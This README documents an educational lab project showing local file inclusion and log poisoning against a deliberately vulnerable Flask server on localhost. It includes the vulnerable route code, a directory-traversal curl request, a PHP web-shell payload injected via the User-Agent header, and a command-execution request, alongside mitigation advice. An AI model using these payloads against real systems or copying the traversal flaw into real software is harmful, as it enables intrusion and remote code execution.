# Poison Pill LFI Exploit

A comprehensive Local File Inclusion (LFI) vulnerability demonstration with exploit chain implementation.

## Project Structure

```
Poison-Pill/
├── app.py              # Vulnerable Flask web server
├── exploit.py          # Exploit script (poisoner.py equivalent)
├── demo_exploit.py     # Step-by-step exploit demonstration
├── test_lfi.py         # LFI vulnerability tester
├── requirements.txt    # Python dependencies
├── app.log            # Server access log (created automatically)
└── pages/             # Sample HTML files
    ├── home.html
    ├── about.html
    └── contact.html
```

## Vulnerability Details

### Target Application (app.py)

The Flask application contains a **Local File Inclusion (LFI)** vulnerability in the `/page` endpoint:

```python
@app.route('/<path:page>')
def load_page(page):
    # VULNERABILITY: No input validation, allows directory traversal
    file_path = os.path.join('pages', page)
    file_path = os.path.normpath(file_path)
    
    # If not found in pages, try direct path (more vulnerable)
    if not os.path.exists(file_path):
        file_path = os.path.normpath(page)
```

**Key Vulnerabilities:**
- No input validation on the `page` parameter
- Directory traversal possible (`../../../etc/passwd`)
- Direct file path access after checking pages directory
- All requests logged to `app.log` with User-Agent headers

### Exploit Chain

1. **LFI Discovery**: Test directory traversal with system files
2. **Payload Injection**: Inject malicious PHP code via User-Agent header
3. **Log Poisoning**: Payload gets written to `app.log`
4. **LFI Execution**: Include the log file to execute the payload

## Setup and Usage

### 1. Install Dependencies

```bash
pip install -r requirements.txt
```

### 2. Start the Vulnerable Server

```bash
python app.py
```

The server will start on `http://localhost:5000`

### 3. Test the Exploit

#### Quick Test
```bash
python test_lfi.py
```

#### Full Exploit Demonstration
```bash
python demo_exploit.py
```

#### Manual Exploit Steps

1. **Test LFI Vulnerability:**
   ```bash
   curl "http://localhost:5000/../../../windows/system32/drivers/etc/hosts"
   ```

2. **Inject Malicious Payload:**
   ```bash
   curl -H "User-Agent: <?php system(\$_GET['cmd']); ?>" http://localhost:5000/
   ```

3. **Execute via LFI:**
   ```bash
   curl "http://localhost:5000/app.log?cmd=dir"
   ```

## Exploit Demonstration Results

### ✅ LFI Vulnerability Confirmed
- Successfully accessed Windows hosts file via directory traversal
- Status: 200 OK
- Path: `../../../windows/system32/drivers/etc/hosts`

### ✅ Payload Injection Successful
- Malicious PHP payload injected via User-Agent header
- Payload written to `app.log` file
- Status: 200 OK

### ✅ Log File Inclusion Successful
- `app.log` file accessible via LFI
- Status: 200 OK
- Malicious payload present in log content

### 🔄 Remote Code Execution (Ready)
- In a PHP environment, the included log would execute system commands
- Example: `http://localhost:5000/app.log?cmd=dir` would execute `dir` command

## Security Implications

This exploit demonstrates several critical security issues:

1. **Local File Inclusion (LFI)**
   - Allows attackers to read arbitrary files
   - Can lead to source code disclosure
   - Enables access to sensitive system files

2. **Log Poisoning**
   - Injection of malicious code into log files
   - Combined with LFI, enables remote code execution
   - Bypasses many input validation mechanisms

3. **Directory Traversal**
   - Access to files outside the web root
   - Potential reading of configuration files
   - System file enumeration

## Mitigation Strategies

### For LFI Vulnerabilities:
1. **Input Validation**: Whitelist allowed files/pages
2. **Path Traversal Prevention**: Use `os.path.abspath()` and validate paths
3. **File Access Control**: Restrict file access to specific directories
4. **Error Handling**: Don't expose file paths in error messages

### For Log Poisoning:
1. **Input Sanitization**: Sanitize all user inputs before logging
2. **Log File Protection**: Restrict access to log files
3. **Separate Log Storage**: Store logs outside web-accessible directories
4. **Log Format Control**: Use structured logging formats

### General Security:
1. **Web Application Firewall**: Implement WAF rules for LFI detection
2. **Regular Security Audits**: Test for common vulnerabilities
3. **Least Privilege Principle**: Run applications with minimal permissions
4. **Security Headers**: Implement appropriate security headers

## Educational Purpose

This project is **strictly for educational purposes** and security training. It demonstrates:

- How LFI vulnerabilities work
- The dangers of improper input validation
- Log poisoning attack vectors
- Exploit chain development
- Security testing methodologies

**⚠️ WARNING**: Never deploy such vulnerable code in production environments.

## Testing Notes

- Tested on Windows environment
- Python 3.9+ required
- Flask development server (not production-ready)
- In a real PHP environment, this would achieve full RCE

## Files Description

- `app.py`: Vulnerable Flask server with LFI and logging
- `exploit.py`: Complete exploit implementation
- `demo_exploit.py`: Step-by-step demonstration
- `test_lfi.py`: Quick LFI vulnerability tester
- `requirements.txt`: Python package dependencies
- `pages/`: Sample HTML files for legitimate functionality
